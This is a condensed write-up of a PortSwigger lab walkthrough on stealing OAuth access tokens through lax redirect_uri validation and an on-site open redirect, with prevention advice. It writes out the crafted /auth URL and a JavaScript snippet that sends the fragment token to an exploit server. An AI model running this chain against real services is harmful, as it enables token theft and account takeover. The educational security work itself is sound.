# Extraction: Youssef Mohammed - Stealing OAuth access tokens via an open redirect (lab walkthrough)

- Vuln type / sub-variant: The canonical token-theft chain: lax redirect_uri (append/path-traversal) + an on-site open redirect on a whitelisted domain + implicit-flow fragment token. Maps the PortSwigger "Stealing OAuth access tokens via an open redirect" PRACTITIONER lab.
- Target type: OAuth client using the implicit flow (response_type=token), with an on-site open redirect (/post/next?path=).
- Recon signal: the blog calls GET /me with the access token; the /auth request has redirect_uri you cannot change wholesale but CAN append to (including ../).
- Root cause: redirect_uri validated by prefix (starts-with the registered /oauth-callback) so appending ../ and using the whitelisted on-site open redirect forwards the token off-site; implicit flow returns the token in the fragment.
- Exploitation steps:
  1. Craft /auth?client_id=...&redirect_uri=https://LAB/oauth-callback/../post/next?path=https://EXPLOIT/exploit&response_type=token&nonce=...&scope=openid%20profile%20email.
  2. The auth server accepts it (starts with the registered callback), the ../ + /post/next?path= open redirect forwards the response to the exploit server, token in the fragment.
  3. Exploit page copies the fragment to a query so it hits the access log: <script>window.location='/?'+document.location.hash.substr(1)</script>; refined to drive the victim through the flow (if no hash, go to the /auth URL; else exfil the hash).
  4. Deliver to victim, read the stolen token from the access log.
  5. Put the token in Authorization: Bearer on GET /me to read the victim's data incl. API key; submit to solve.
- Bypasses used: redirect_uri prefix-validation + path traversal (/oauth-callback/../); on-site open redirect chaining; implicit-flow fragment extraction via a JS gadget.
- Impact: access-token theft -> read victim data / API key -> ATO.
- Bounty: n/a (lab walkthrough, isAccessibleForFree).
- One-line lesson: when you can only append to redirect_uri, traverse to an on-site open redirect and let the implicit-flow fragment carry the token to your server; a tiny location.hash script exfiltrates it.
- Prevention: exact redirect_uri match; no on-site open redirects; avoid implicit flow.
- Source: Youssef Mohammed, Stealing OAuth access tokens via an open redirect. https://medium.com/@youssefmohammed4015/stealing-oauth-access-tokens-via-an-open-redirect-c7ab9d35984c
